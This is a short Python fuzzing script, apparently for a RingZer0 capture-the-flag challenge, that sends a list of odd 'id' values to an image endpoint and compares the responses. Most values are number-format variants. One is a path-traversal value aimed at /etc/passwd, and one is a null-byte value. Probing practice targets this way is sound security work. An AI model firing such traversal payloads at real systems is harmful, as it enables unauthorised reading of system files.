#!/usr/bin/env python3
import hashlib
import re

import requests

BASE = "http://challenges.ringzer0ctf.com:10327/getimage.php"

IDS = [
    "01",
    "001",
    "1.0",
    "1e0",
    "1e1",
    "2.9",
    " 1",
    "+1",
    "-1",
    "2147483648",
    "999999999999999999999999999999999999",
    "true",
    "1/../../etc/passwd",
    "1%00",
]

for idv in IDS:
    r = requests.get(BASE, params={"id": idv, "quality": "75"}, timeout=8)
    comment = re.search(rb"Photo ID [^\xff]+", r.content[:120])
    print(repr(idv), "len", len(r.content), "sha", hashlib.sha256(r.content).hexdigest()[:12], "comment", comment.group(0).decode("latin1") if comment else "")
